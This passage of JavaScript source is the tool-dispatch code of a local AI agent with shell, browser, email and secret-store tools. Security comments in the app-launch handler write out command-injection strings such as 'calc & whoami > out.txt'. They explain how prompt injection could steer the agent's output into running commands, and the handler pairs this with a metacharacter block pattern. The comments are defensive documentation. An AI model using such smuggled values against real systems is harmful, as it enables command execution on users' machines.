        const files = (await fs.readdir(scriptsDir)).filter((f) => f.endsWith('.ps1') || f.endsWith('.js'));
        if (files.length === 0) return 'The Automation Vault is empty.';
        return `Available scripts:\n` + files.map((f) => `- ${f}`).join('\n');
    }

    // ── SKILLS ────────────────────────────────────────────────────────────────

    if (name === 'save_skill')
        return saveSkill(
            args.name,
            args.description || 'No description provided',
            args.workflowMd || args.content || args.workflow || '',
        );
    if (name === 'list_skills') return listSkills();
    if (name === 'get_skill') return getSkill(args.name);
    if (name === 'search_skills') return searchSkills(args.query);

    // ── TASK MANAGEMENT ───────────────────────────────────────────────────────

    if (name === 'todo_add') return todoAdd(args.task, args.priority);
    if (name === 'todo_list') return todoList(args.filter);
    if (name === 'todo_complete') return todoComplete(args.id);
    if (name === 'todo_remove') return todoRemove(args.id);

    // ── FILE I/O ──────────────────────────────────────────────────────────────
    if (name === 'read_file') {
        const pathArg = args.filePath || args.file_path || args.path || args.filename;
        return readFile(pathArg, args.maxKb);
    }
    if (name === 'write_file') {
        const pathArg = args.filePath || args.file_path || args.path || args.filename;
        return writeFile(pathArg, args.content, args.overwrite);
    }
    if (name === 'append_file') return appendFile(args.filePath, args.content);
    if (name === 'list_directory') return listDirectory(args.dirPath, args.recursive ?? false);

    // ── CODE ATLAS ────────────────────────────────────────────────────────────
    if (name === 'code_atlas_scan') {
        return formatScanForPrompt(await scanCodeAtlas(args.rootDir));
    }
    if (name === 'code_atlas_search') {
        const rows = searchCodeAtlas(args.rootDir, args.query, { limit: args.limit ?? 15 });
        return formatSearchResultsForPrompt(rows, args.query);
    }
    if (name === 'code_atlas_overview') {
        return formatOverviewForPrompt(getCodeAtlasOverview(args.rootDir));
    }
    if (name === 'code_atlas_dependencies') {
        const direction = args.direction === 'incoming' ? 'incoming' : 'outgoing';
        const rows = getCodeDependencies(args.rootDir, args.filePath, { direction, depth: args.depth ?? 2 });
        return formatDependenciesForPrompt(rows, args.filePath, direction);
    }
    if (name === 'code_atlas_set_purpose') {
        const result = setCodeFilePurpose(args.rootDir, args.filePath, args.purpose);
        return formatSetPurposeForPrompt(result, args.filePath);
    }

    // ── SECRETS & ENV ─────────────────────────────────────────────────────────

    if (name === 'manage_secrets') {
        // ── OS-PROTECTED SECRETS (assessment finding H-3) ────────────────────
        // This previously wrote the value as cleartext into vault/.env and told
        // the user it had been "securely saved". It had not: any process running
        // as this user — including a script the agent itself was talked into
        // writing — could read every credential.
        //
        // Note also the old `new RegExp('^' + args.key + '=.*$')`: a key containing
        // regex metacharacters could match and clobber unrelated entries. Keys are
        // now used as plain object keys, so that class is gone entirely.
        const { setSecret, deleteSecret, listSecretKeys, describeProtection } =
            await import('../src/security/secretStore.js');

        const action = String(args.action || (args.value !== undefined ? 'set' : 'list')).toLowerCase();

        if (action === 'list') {
            const keys = await listSecretKeys();
            const prot = await describeProtection();
            return keys.length
                ? `Stored secrets (${prot.backend}): ${keys.map((k) => k.key).join(', ')}\nValues are never displayed.`
                : `No secrets are stored. Protection backend: ${prot.backend}.`;
        }

        if (action === 'delete' || action === 'remove') {
            if (!args.key) return 'Error: manage_secrets delete requires a key.';
            return (await deleteSecret(args.key))
                ? `Secret '${args.key}' deleted.`
                : `No secret named '${args.key}' was stored.`;
        }

        if (!args.key || args.value === undefined || args.value === null || args.value === '') {
            return 'Error: manage_secrets requires both a key and a value to store a secret.';
        }

        const { backend } = await setSecret(args.key, args.value);
        const protection = await describeProtection();

        if (broadcastMsg) {
            // The KEY only — broadcasting the value would defeat the point.
            broadcastMsg({
                type: 'log',
                message: `[Security] Secret '${args.key}' stored using ${backend}.`,
            });
        }
        return `Secret '${args.key}' stored using ${backend}.\n${protection.detail}\nDo not ask the user to type secrets into the chat.`;
    }

    // ── SYSTEM / OS ───────────────────────────────────────────────────────────

    if (name === 'get_pc_diagnostics') {
        const stats = await getPcDiagnostics();
        const say = (n) => (n === null ? 'not known' : `${n}%`);
        return `CPU Usage: ${say(stats.cpu)}, Memory Usage: ${say(stats.memory)}, Disk Usage: ${say(stats.disk)}`;
    }

    if (name === 'ensure_sandbox_ready') {
        // Deliberately NOT implemented via open_application, which reports success
        // the moment a process spawns. Docker's daemon answers 30 to 60 seconds
        // later, so "launched" and "ready" are different claims and only one of
        // them makes verification possible.
        const { ensureSandboxReady, describeReadiness } = await import('../src/utils/sandboxLifecycle.js');

        const result = await ensureSandboxReady({
            trace: (m) => broadcastMsg && broadcastMsg({ type: 'log', message: `[SANDBOX] ${m}` }),
        });

        await logAudit(
            sessionId,
            'CRUCIBLE',
            'SANDBOX_LIFECYCLE',
            describeReadiness(result),
            { ready: result.ready, startedByCairn: result.started, waitedMs: result.waitedMs },
            'CRUCIBLE',
        );

        if (result.ready) {
            if (result.started) {
                // Tell the sandbox module, so every verification from here on
                // discloses that the environment was altered during this session —
                // and so its cached "Docker unavailable" verdict is discarded
                // rather than outliving the condition it described.
                const { markSandboxStartedByCairn } = await import('../src/utils/sandbox.js');
                markSandboxStartedByCairn();
            }
            return (
                describeReadiness(result) +
                (result.started
                    ? ' Runtime verification is now available. Note for any report you write: the sandbox was started by CAIRN during this session, it was not already running.'
                    : '')
            );
        }
        return (
            `The container runtime is NOT ready. ${result.reason} ` +
            `Verification will fall back to static checks only. Do not describe code as sandbox-verified.`
        );
    }

    if (name === 'open_application') {
        // H-4: `exec('start ' + appName)` ran the value through a shell, so
        // appName = "calc & whoami > out.txt" executed both. The app name comes
        // from model output, which makes it attacker-influenceable via prompt
        // injection.
        //
        // ── THE FIX FOR H-4 WAS NOT THE FIX FOR THE CLASS (2026-09-19) ──────
        //
        // The comment that stood here said "execFile with an argument array
        // cannot be broken out of". That is true of execFile and FALSE of what
        // this code did with it: `execFile('cmd.exe', ['/c','start','',appName])`
        // hands the value to cmd.exe, which RE-PARSES its own command line. The
        // shell was removed and the value was then handed to a shell
        // interpreter, so the argv array bought nothing on Windows.
        //
        // The metacharacter filter below looks like the control and is not one:
        // it rejects & | ; < > ` $ and newlines, and says nothing about SPACES,
        // QUOTES or FLAGS. `powershell.exe -Command "New-Item pwned.txt"` passes
        // it untouched and executes, because `start` accepts a command line
        // rather than a file name.
        //
        // Found by the first outside review (2026-09-19), which also observed
        // that the gate never read this argument at all -- see `appName` in
        // src/trust/executionPayload.js. Two independent holes, one tool.
        //
        // Windows now goes through Start-Process -FilePath with the value
        // delivered in the ENVIRONMENT, never on a command line. -FilePath takes
        // exactly one file to launch, so trailing flags cannot be smuggled, and
        // nothing interpolates. This is the pattern scripts/verify-signature.js
        // already uses for the same reason ($env:CAIRN_VERIFY_TARGET).
        const appName = String(args.appName || '').trim();
        if (!appName) return 'Error: open_application requires an appName.';
        // Kept as defence in depth, NOT as the control. The control is structural.
        if (/[&|;<>`$\n\r]/.test(appName)) {
            return `Refused to open '${appName}': the application name contains shell metacharacters.`;
        }

        return new Promise((resolve) => {
            const cb = (err) =>
                err
                    ? resolve(`Failed to open ${appName}. Error: ${err.message}`)
                    : resolve(`Successfully launched ${appName}.`);

            if (process.platform === 'win32') {
                execFile(
                    'powershell.exe',
                    [
                        '-NoProfile',
                        '-NonInteractive',
                        '-Command',
                        'Start-Process -FilePath $env:CAIRN_OPEN_TARGET',
                    ],
                    {
                        timeout: 15000,
                        env: { ...process.env, CAIRN_OPEN_TARGET: appName },
                    },
                    cb,
                );
            } else if (process.platform === 'darwin') {
                execFile('open', [appName], { timeout: 15000 }, cb);
            } else {
                execFile('xdg-open', [appName], { timeout: 15000 }, cb);
            }
        });
    }

    if (name === 'get_clipboard') {
        try {
            const text = await clipboardy.read();
            return text ? `Clipboard contents:\n\n${text}` : 'Clipboard is empty.';
        } catch (e) {
            return `Failed to read clipboard: ${e.message}`;
        }
    }

    if (name === 'set_clipboard') {
        try {
            await clipboardy.write(args.text);
            return `Clipboard updated with ${args.text.length} characters.`;
        } catch (e) {
            return `Failed to write to clipboard: ${e.message}`;
        }
    }

    // ── MEMORY ────────────────────────────────────────────────────────────────

    if (name === 'manage_memory') return manageMemoryAction(args.action, args.fact ?? args);

    if (name === 'search_memory') {
        try {
            const query = args.query;
            const topK = Math.min(Math.max(parseInt(args.topK) || 5, 1), 10);
            if (!query) return 'Error: query is required for search_memory.';

            const [episodes, knowledge] = await Promise.all([
                searchEpisodes(query, { topK, minScore: 0.2 }),
                searchKnowledge(query, { limit: 3 }),
            ]);

            const parts = [];
            if (episodes.length > 0) {
                parts.push(`Episodes:\n${formatEpisodesForPrompt(episodes)}`);
            }
            if (knowledge.length > 0) {
                parts.push(`Knowledge:\n${formatKnowledgeForPrompt(knowledge)}`);
            }

            if (parts.length === 0) return `No memory found matching "${query}".`;
            // Marked, so the egress gate recognises memory in any later cloud
            // payload this result is carried in -- see src/memory/memoryMarker.js.
            return `${MEMORY_RESULT_MARKER}\nMemory search results for "${query}":\n\n${parts.join('\n\n')}`;
        } catch (e) {
            return `Memory search failed: ${e.message}`;
        }
    }

    if (name === 'get_graph') {
        try {
            const entity = args.entity;
            const depth = Math.min(parseInt(args.depth) || 2, 4);
            if (!entity) return 'Error: entity is required for get_graph.';
            const rows = traverse(entity, depth);
            if (!rows || rows.length === 0) return `No graph relationships found for "${entity}".`;
            return `${MEMORY_RESULT_MARKER}\nKnowledge graph for "${entity}":\n${formatTraversalForPrompt(rows)}`;
        } catch (e) {
            return `Graph traversal failed: ${e.message}`;
        }
    }

    if (name === 'calculate') {
        try {
            const result = safeCalculate(args.expression);
            if (typeof result === 'undefined' || result === null) {
                return `Could not evaluate expression: "${args.expression}"`;
            }
            return `${args.expression} = ${result}`;
        } catch (e) {
            return `Calculation error for "${args.expression}": ${e.message}`;
        }
    }

    if (name === 'get_datetime') {
        // Locale and zone come from the operator's machine via src/utils/locale.js.
        // This previously hardcoded 'en-GB' with `hour12: true` — a 12-hour clock
        // bolted onto a 24-hour locale, so even the one place that had considered
        // locale got it wrong, and no other locale was reachable at all.
        const tz = args.timezone || getTimeZone();
        const format = args.format || 'full';
        const now = new Date();

        try {
            if (format === 'iso') return now.toISOString();
            const opts = { timeZone: tz };
            if (format === 'date' || format === 'full') {
                opts.weekday = 'long';
                opts.year = 'numeric';
                opts.month = 'long';
                opts.day = 'numeric';
            }
            if (format === 'time' || format === 'full') {
                opts.hour = '2-digit';
                opts.minute = '2-digit';
                opts.second = '2-digit';
                // hour12 left to the locale — forcing it is what produced
                // "14:30 PM"-class output on 24-hour locales.
                opts.timeZoneName = 'short';
            }
            return new Intl.DateTimeFormat(getLocale(), opts).format(now);
        } catch (e) {
            return `Date/time error (timezone "${tz}"): ${e.message}. Using system time: ${now.toString()}`;
        }
    }

    // ── WEB / SEARCH ──────────────────────────────────────────────────────────

    if (name === 'search_web') return searchWeb(args.query);
    if (name === 'web_extract') return extractWebPage(args.url);

    // ── BROWSER ───────────────────────────────────────────────────────────────

    if (name === 'browse_and_act') {
        if (!args.startUrl) return "Error: 'startUrl' parameter is required for browse_and_act.";
        try {
            if (!globalBrowser) {
                if (broadcastMsg)
                    broadcastMsg({ type: 'log', message: `[Browser] Launching for ${args.startUrl}...` });
                const puppeteer = await import('puppeteer');
                globalBrowser = await puppeteer.default.launch({
                    headless: false,
                    defaultViewport: null,
                    args: ['--start-maximized', '--no-sandbox'],
                });
            }
            if (!globalPage) {
                const pages = await globalBrowser.pages();
                globalPage = pages.length > 0 ? pages[0] : await globalBrowser.newPage();
                await globalPage.setCookie({
                    name: 'CONSENT',
                    value: 'YES+cb.20210418-17-p0.en+FX+381',
                    domain: '.google.com',
                });
            }
            await globalPage.goto(args.startUrl, { waitUntil: 'networkidle2', timeout: 30000 });

            let log = `Navigated to ${args.startUrl}\n`;
            let extractedData = '';

            if (args.actions && Array.isArray(args.actions)) {
                for (const action of args.actions) {
                    if (action.action === 'click') {
                        await globalPage.waitForSelector(action.selector, { timeout: 5000 });
                        await globalPage.click(action.selector);
                        await new Promise((r) => setTimeout(r, 1000));
                        log += `Clicked ${action.selector}\n`;
                    } else if (action.action === 'type') {
                        await globalPage.waitForSelector(action.selector, { timeout: 5000 });
                        await globalPage.type(action.selector, action.text, { delay: 50 });
                        log += `Typed into ${action.selector}\n`;
                    } else if (action.action === 'extract') {
                        let text = '';
                        if (action.selector === 'body' || !action.selector) {
                            text = await globalPage.evaluate(() => document.body.innerText);
                        } else {
                            await globalPage.waitForSelector(action.selector, { timeout: 5000 });
                            text = await globalPage.$eval(action.selector, (el) => el.innerText);
                        }
                        extractedData += `\n[Extracted from ${action.selector || 'body'}]:\n${text.substring(0, 4000)}\n`;
                        log += `Extracted from ${action.selector}\n`;
                    } else if (action.action === 'wait') {
                        const timeout = action.timeout || 5000;
                        await globalPage.waitForSelector(action.selector, { timeout });
                        log += `Waited for ${action.selector}\n`;
                    }
                }
            }

            const screenshotBuffer = await globalPage.screenshot({ type: 'png', encoding: 'base64' });
            const url = await globalPage.url();
            if (broadcastMsg)
                broadcastMsg({ type: 'screenshot', url, data: `data:image/png;base64,${screenshotBuffer}` });

            return log + (extractedData ? `\nData:\n${extractedData}` : '');
        } catch (err) {
            return `Browser task failed: ${err.message}`;
        }
    }

    if (name === 'publish_pdf') {
        if (!args.title || !args.markdownContent)
            return "Error: 'title' and 'markdownContent' parameters are required for publish_pdf.";
        try {
            if (broadcastMsg)
                broadcastMsg({
                    type: 'log',
                    message: `[Publishing] Typesetting manuscript: ${args.title}...`,
                });

            const marked = await import('marked');
            const puppeteer = await import('puppeteer');

            const htmlContent = marked.parse(args.markdownContent);
            const theme = args.theme || 'academic';
            const isDark = theme === 'dark';
            const bg = isDark ? '#1a1a1a' : '#ffffff';
            const fg = isDark ? '#eaeaea' : '#222222';
            const accent = isDark ? '#4dabf7' : '#1c7ed6';
            const fontFam =
                theme === 'academic'
                    ? "'Georgia', 'Times New Roman', serif"
                    : "'Inter', 'Segoe UI', sans-serif";

            const fullHtml = `
            <!DOCTYPE html>
            <html lang="en">
            <head>
                <meta charset="UTF-8">
                <meta name="viewport" content="width=device-width, initial-scale=1.0">
                <title>${args.title}</title>
                <link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;600;700&display=swap" rel="stylesheet">
                <style>
                    :root {
                        --bg: ${bg};
                        --fg: ${fg};
                        --accent: ${accent};
                        --font-main: ${fontFam};
                    }
            body {
                font-family: var(--font-main);
                background-color: var(--bg);
                color: var(--fg);
                line-height: 1.8;
                margin: 0;
                padding: 0;
                        -webkit-font-smoothing: antialiased;
                    }
                    .page {
                max-width: 800px;
                margin: 0 auto;
                padding: 60px 80px;
                    }
            h1 {
                font-size: 2.8em;
                font-weight: 700;
                line-height: 1.2;
                margin-bottom: 0.2em;
                border-bottom: 2px solid var(--accent);
                padding-bottom: 20px;
                    }
            h2 {
                font-size: 1.8em;
                font-weight: 600;
                margin-top: 2em;
                color: var(--accent);
                    }
            h3 { font-size: 1.4em; font-weight: 600; margin-top: 1.5em; }
            p { font-size: 1.1em; margin-bottom: 1.5em; text-align: justify; }
            a { color: var(--accent); text-decoration: none; }
            blockquote {
                border-left: 4px solid var(--accent);
                margin: 2em 0;
                padding: 1em 2em;
                background: ${isDark ? '#2a2a2a' : '#f8f9fa'};
                font-style: italic;
                    }
            code {
                font-family: 'Courier New', Courier, monospace;
                background: ${isDark ? '#333' : '#eee'};
                padding: 0.2em 0.4em;
                border-radius: 4px;
                font-size: 0.9em;
                    }
            pre {
                background: ${isDark ? '#111' : '#f4f4f4'};
                padding: 20px;
                border-radius: 8px;
                overflow-x: auto;
                    }
            pre code { background: transparent; padding: 0; }
                    .footer {
                margin-top: 60px;
                text-align: center;
                font-size: 0.9em;
                color: #888;
                border-top: 1px solid #ddd;
                padding-top: 20px;
                    }
                    @media print {
                body { background: white !important; color: black !important; }
                blockquote { background: #f8f9fa !important; }
                pre { background: #f4f4f4 !important; }
                        .page { padding: 0; }
                    }
                </style>
            </head>
            <body>
                <div class="page">
                    <h1>${args.title}</h1>
                    <div class="content">
                        ${htmlContent}
                    </div>
                </div>
            </body>
            </html>
            `;

            const vaultDir = VAULT_DIR;
            if (!(await fileExists(vaultDir))) await fs.mkdir(vaultDir, { recursive: true });

            const tempHtmlPath = path.join(vaultDir, 'temp_typeset.html');
            await fs.writeFile(tempHtmlPath, fullHtml, 'utf8');

            const browser = await puppeteer.default.launch({ headless: 'new' });
            const page = await browser.newPage();
            const fileUrl = 'file:///' + tempHtmlPath.replace(/\\/g, '/');
            await page.goto(fileUrl, { waitUntil: 'networkidle0' });

            const safeTitle = args.title.replace(/[^a-z0-9]/gi, '_').toLowerCase();
            const pdfPath = path.join(vaultDir, `${safeTitle}.pdf`);

            await page.pdf({
                path: pdfPath,
                format: 'A4',
                printBackground: true,
                margin: { top: '20mm', bottom: '20mm', left: '20mm', right: '20mm' },
            });

            await browser.close();
            await fs.unlink(tempHtmlPath).catch(() => {});

            return `Manuscript published successfully to: ${pdfPath}`;
        } catch (err) {
            return `Publishing failed: ${err.message}`;
        }
    }

    if (name === 'browser_open') {
        try {
            if (!args.url) return 'Error: url is required.';
            const puppeteer = await import('puppeteer');
            if (!globalBrowser) {
                globalBrowser = await puppeteer.default.launch({ headless: false, args: ['--no-sandbox'] });
            }
            if (!globalPage) {
                globalPage = await globalBrowser.newPage();
                await globalPage.setViewport({ width: 1280, height: 800 });
                await globalPage.setCookie({
                    name: 'CONSENT',
                    value: 'YES+cb.20210418-17-p0.en+FX+381',
                    domain: '.google.com',
                });
            }
            await globalPage.goto(args.url, { waitUntil: 'networkidle2' });
            return `Successfully opened ${args.url} in interactive browser.`;
        } catch (err) {
            return `Failed to open website: ${err.message}`;
        }
    }

    if (name === 'browser_click') {
        try {
            if (!globalPage) return 'No active browser session. Call browser_open first.';
            await globalPage.waitForSelector(args.selector, { timeout: 5000 });
            await globalPage.click(args.selector);
            await new Promise((r) => setTimeout(r, 1000));
            return `Clicked element: ${args.selector}`;
        } catch (err) {
            return `Failed to click element: ${err.message}`;
        }
    }

    if (name === 'browser_type') {
        try {
            if (!globalPage) return 'No active browser session. Call browser_open first.';
            await globalPage.waitForSelector(args.selector, { timeout: 5000 });
            await globalPage.type(args.selector, args.text, { delay: 50 });
            return `Typed "${args.text}" into element: ${args.selector}`;
        } catch (err) {
            return `Failed to type into element: ${err.message}`;
        }
    }

    if (name === 'browser_extract') {
        try {
            if (!globalPage) return 'No active browser session. Call browser_open first.';
            const text = await globalPage.evaluate(() => document.body.innerText);
            const clean = text
                .replace(/[\r\n]+/g, '\n')
                .replace(/\s{2,}/g, ' ')
                .substring(0, 8000);
            return `Extracted text from current page:\n\n${clean}`;
        } catch (err) {
            return `Failed to extract text: ${err.message}`;
        }
    }

    if (name === 'browser_screenshot') {
        try {
            if (!globalPage) return 'No active browser session. Call browser_open first.';
            const screenshotBuffer = await globalPage.screenshot({ type: 'png', encoding: 'base64' });
            const url = await globalPage.url();
            if (broadcastMsg)
                broadcastMsg({ type: 'screenshot', url, data: `data:image/png;base64,${screenshotBuffer}` });
            return `Screenshot captured from ${url}. Image sent to the UI.`;
        } catch (err) {
            return `Failed to take screenshot: ${err.message}`;
        }
    }

    if (name === 'browser_wait') {
        try {
            if (!globalPage) return 'No active browser session. Call browser_open first.';
            const timeout = args.timeoutMs || 10000;
            await globalPage.waitForSelector(args.selector, { timeout });
            return `Element found: ${args.selector}`;
        } catch (err) {
            return `Selector not found within timeout: ${args.selector}. Error: ${err.message}`;
        }
    }

    if (name === 'browser_scroll') {
        try {
            if (!globalPage) return 'No active browser session. Call browser_open first.';
            const direction = args.direction || 'down';
            const pixels = args.pixels || 500;

            if (direction === 'top') {
                await globalPage.evaluate(() => window.scrollTo(0, 0));
            } else if (direction === 'bottom') {
                await globalPage.evaluate(() => window.scrollTo(0, document.body.scrollHeight));
            } else if (direction === 'up') {
                await globalPage.evaluate((px) => window.scrollBy(0, -px), pixels);
            } else {
                await globalPage.evaluate((px) => window.scrollBy(0, px), pixels);
            }
            await new Promise((r) => setTimeout(r, 500));
            return `Scrolled ${direction}${['top', 'bottom'].includes(direction) ? '' : ` by ${pixels}px`}.`;
        } catch (err) {
            return `Failed to scroll: ${err.message}`;
        }
    }

    if (name === 'browser_close') {
        try {
            if (globalBrowser) {
                await globalBrowser.close();
                globalBrowser = null;
                globalPage = null;
                return 'Browser session closed.';
            }
            return 'No active browser session to close.';
        } catch (err) {
            return `Failed to close browser: ${err.message}`;
        }
    }

    // ── SCHEDULING ────────────────────────────────────────────────────────────

    if (name === 'schedule_task') return scheduleTask(args.scriptName, args.cronExpression, args.label);
    if (name === 'list_schedules') return listSchedules();
    if (name === 'remove_schedule') return removeSchedule(args.id);

    // ── COMMUNICATIONS ────────────────────────────────────────────────────────

    if (name === 'voice_alert') {
        if (broadcastMsg) {
            broadcastMsg({ type: 'log', message: `[Voice Alert] ${args.message}` });
            broadcastMsg({ type: 'speak', text: args.message });
        }
        return 'Voice alert played through PC speakers.';
    }

    if (name === 'desktop_notify') {
        notifier.notify({
            title: args.title || `${AGENT_NAME} Notification`,
            message: args.message,
            sound: true,
            wait: false,
        });
        return 'Windows desktop notification sent.';
    }

    if (name === 'email_send') {
        try {
            const nodemailer = await import('nodemailer');
            const { SMTP_HOST, SMTP_PORT, SMTP_USER, SMTP_PASS, SMTP_FROM } = process.env;

            if (!SMTP_HOST || !SMTP_USER || !SMTP_PASS) {
                return 'Email not configured. Add SMTP_HOST, SMTP_USER, and SMTP_PASS to your .env file.';
            }

            const transporter = nodemailer.default.createTransport({
                host: SMTP_HOST,
                port: parseInt(SMTP_PORT) || 587,
                secure: parseInt(SMTP_PORT) === 465,
                auth: { user: SMTP_USER, pass: SMTP_PASS },
            });

            const mailOptions = {
                from: SMTP_FROM || SMTP_USER,
                to: args.to,
                subject: args.subject,
                [args.html ? 'html' : 'text']: args.body,
            };

            await transporter.sendMail(mailOptions);
            return `Email sent successfully to ${args.to} — Subject: "${args.subject}"`;
        } catch (e) {
            return `Email send failed: ${e.message}`;
        }
    }

    // ── EXECUTE COMMAND (PowerShell) ──────────────────────────────────────────

    if (name === 'execute_command') {
        const commandStr = args.command || '';

        const strixAudit = runStrixAudit(commandStr, 'powershell');
        if (!strixAudit.pass) {
            logAudit(sessionId, 'CAIRN', 'STRIX_SECURITY_BLOCK', strixAudit.alertMessage, {
                commandStr,
                strixAudit,
            });
            return `SECURITY CONTRACT VIOLATION: Strix Security Audit BLOCKED command execution:\n${strixAudit.issues.join('\n')}\n\nExecution terminated.`;
        }

        const approvedCmds = await getApprovedCommands();
        const isApproved = approvedCmds.includes(commandStr);

        const isReadOnly = commandIsReadOnlyInvocation(commandStr);

        if (!isApproved && !isReadOnly) {
            const { requestApproval } = await import('../src/api/approvals.js');
            const decision = await requestApproval(
                'execute_command',
                commandStr,
                'native_exec',
                'terminal',
                broadcastMsg,
                sessionId,
            );

            if (decision === 'deny') {
                return `SECURITY BLOCK: User denied permission to run command: '${commandStr}'.`;
            }

            if (decision === 'approve_always') {
                await addApprovedCommand(commandStr);
                if (broadcastMsg)
                    broadcastMsg({ type: 'log', message: `[WHITELIST] Command added to whitelist.` });
            }
        }

        if (process.platform !== 'win32') {
            return `UNSUPPORTED PLATFORM: PowerShell command execution is only available on Windows hosts (current platform: '${process.platform}').`;
        }

        return new Promise(async (resolve) => {
            try {
                const scratchDir = path.join(VAULT_DIR, 'scratch');
                await fs.mkdir(scratchDir, { recursive: true });
                const tmpFile = path.join(scratchDir, `cairn_exec_${Date.now()}_${tempSuffix()}.ps1`);
                const psCode = commandStr.startsWith('\uFEFF') ? commandStr : '\uFEFF' + commandStr;
                await fs.writeFile(tmpFile, psCode, 'utf8');

                // This path is the ad-hoc sibling of `run_saved_script` and must fail
                // the same way. It previously used `exec()` with an interpolated
                // command string and reported every failure as `Command failed:
                // ${stderr}` \u2014 so an execution-policy refusal, a missing
                // powershell.exe or a 30s timeout all arrived looking like the
                // operator's command was wrong. That is the exact defect that was
                // fixed in `run_saved_script`; it survived here because the two
                // routes were written separately and only one was audited.
                //
                // `execFile` with an argv array also removes the shell: `tmpFile` is
                // interpolated from VAULT_DIR, so a vault path containing a space,
                // `&` or a quote was a broken or injectable command line rather than
                // a quoting nuisance.
                const bin = 'powershell.exe';
                execFile(
                    bin,
                    ['-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', tmpFile],
                    // The ad-hoc sibling of run_saved_script, and it must be scrubbed
                    // the same way for the same reason. Two routes written separately
                    // is how the last defect here survived an audit of only one.
                    { timeout: 30000, env: childEnv() },
                    async (err, stdout, stderr) => {
                        try {
                            await fs.unlink(tmpFile);
                        } catch (_) {}
                        if (err) {
                            const env = classifyEnvironmentFailure(err, stderr, bin);
                            resolve(env || `Command failed: ${describeProcessFailure(err, stdout, stderr)}`);
                        } else {
                            resolve(String(stdout).trim() || '[Command ran successfully with no output]');
                        }
                    },
                );
            } catch (err) {
                resolve(`Command execution error: ${err.message}`);
            }
        });
    }

    // ── COMPUTER VISION ──────────────────────────────────────────────────
    // ── CALENDAR ───────────────────────────────────────────────────────
    if (name === 'calendar_query') {
        const { days = 7, calendarFile } = args;
        return calendarQuery(days, calendarFile);
    }

    if (name === 'calendar_create_event') {
        return calendarCreateEvent(args);
    }

    // ── EVENT BUS ───────────────────────────────────────────────────────────
    if (name === 'post_event') {
        const { event, data = {} } = args;
        const { eventBus } = await import('../src/events/eventBus.js');
        eventBus.post(event, data);
        return `Event '${event}' posted to CAIRN event bus.`;
    }

    // ── CLARIFICATION ─────────────────────────────────────────────────────────
    if (name === 'needs_clarification') {
        return JSON.stringify({ __type: 'needs_clarification', question: args.question });
    }

    // ── CODE SANDBOX (Python) ─────────────────────────────────────────────────
    if (name === 'run_python_sandbox') {
        const timeoutSeconds = Math.min(Math.max(parseInt(args.timeoutSeconds) || 30, 5), 120);

        const { requestApproval } = await import('../src/api/approvals.js');
        const decision = await requestApproval(
            'run_python_sandbox',
            args.code,
            'native_exec',
            'terminal',
            broadcastMsg,
            sessionId,
        );

        if (decision === 'deny') {
            return `SECURITY BLOCK: User denied permission to run python sandbox code.`;
        }

        const { runInSandbox } = await import('../src/utils/sandbox.js');
        const result = await runInSandbox(args.code, 'python', { timeoutSeconds });

        if (!result.sandboxed) {
            return `[UNVERIFIED - NOT EXECUTED] ${result.reason}\n\nRefusing to run this code unsandboxed. Install Docker to enable python sandbox execution.`;
        }

        if (!result.ranSuccessfully) {
            return `Sandbox execution failed: ${result.reason}\n${result.output}`;
        }

        return result.output || '[Script ran successfully with no output]';
    }

    // ── DESKTOP VISION ─────────────────────────────────────────────────────────
    if (name === 'desktop_screenshot_analyze') {
        if (process.platform !== 'win32') {
            return `UNSUPPORTED PLATFORM: Desktop screenshot capture is only available on Windows hosts (current platform: '${process.platform}').`;
        }
        const { prompt = 'What is currently visible on the screen?' } = args;
        const keyConfig = await import('../config/index.js');
        if (!(keyConfig.GEMINI_API_KEY || keyConfig.CLOUD_API_KEY))
            return 'Vision API key required. Add GEMINI_API_KEY to .env';
        // Before the capture, not after: a refused request must not have taken a
        // picture of the operator's screen, let alone broadcast it.
        const refused = await gateScreenEgress(name, prompt, broadcastMsg, sessionId);
        if (refused) return refused;
        try {
            if (broadcastMsg)
                broadcastMsg({ type: 'log', message: '[Vision] Capturing desktop screenshot...' });

            const tmpDir = path.join(VAULT_DIR, '_sandbox');
            await fs.mkdir(tmpDir, { recursive: true });
            const screenshotPath = path.join(tmpDir, `desktop_${Date.now()}_${tempSuffix()}.png`);

            await new Promise((resolve, reject) => {
                const psCmd = `Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.Screen]::PrimaryScreen | Out-Null; $bmp = New-Object System.Drawing.Bitmap([System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Width, [System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Height); $g = [System.Drawing.Graphics]::FromImage($bmp); $g.CopyFromScreen(0,0,0,0,$bmp.Size); $bmp.Save('${screenshotPath.replace(/\\/g, '\\\\')}'); $g.Dispose(); $bmp.Dispose()`;
                exec(
                    `powershell.exe -NoProfile -NonInteractive -Command "${psCmd}"`,
                    { timeout: 10000 },
                    (err) => {
                        if (err) reject(new Error(`Screenshot capture failed: ${err.message}`));
                        else resolve();
                    },
                );
            });

            const screenshotBuffer = await fs.readFile(screenshotPath);
            const base64 = screenshotBuffer.toString('base64');
            try {
                await fs.unlink(screenshotPath);
            } catch (_) {}

            if (broadcastMsg)
                broadcastMsg({ type: 'screenshot', url: 'desktop', data: `data:image/png;base64,${base64}` });

            const { GoogleGenerativeAI } = await import('@google/generative-ai');
            const configMod = await import('../config/index.js');
            const apiKey = configMod.GEMINI_API_KEY || configMod.CLOUD_API_KEY;
            if (!apiKey) return 'Vision API key required. Add GEMINI_API_KEY to .env';

            const genAI = new GoogleGenerativeAI(apiKey);
            const visionModel = genAI.getGenerativeModel({ model: DEFAULT_CLOUD_MODEL });
            const result = await visionModel.generateContent([
                prompt,
                { inlineData: { mimeType: 'image/png', data: base64 } },
            ]);
            return result.response.text();
        } catch (e) {
            return `Desktop vision failed: ${e.message}`;
        }
    }

    // ── ATLASSIAN REST TOOL HANDLERS ──────────────────────────────────────────

    if (name === 'jira_create_issue') {
        const domain = process.env.ATLASSIAN_DOMAIN || 'sandbox.atlassian.net';
        const email = process.env.ATLASSIAN_EMAIL || 'user@company.com';
        const token = process.env.ATLASSIAN_TOKEN || '';

        if (!token) {
            return `[JIRA REST MOCK] Created Jira Issue in Project '${args.projectKey}': Summary="${args.summary}" (Status: UNCONFIGURED - Set ATLASSIAN_TOKEN in .env to connect live).`;
        }

        try {
            const auth = Buffer.from(`${email}:${token}`).toString('base64');
            const res = await fetch(`https://${domain}/rest/api/3/issue`, {
                method: 'POST',
                headers: {
                    Authorization: `Basic ${auth}`,
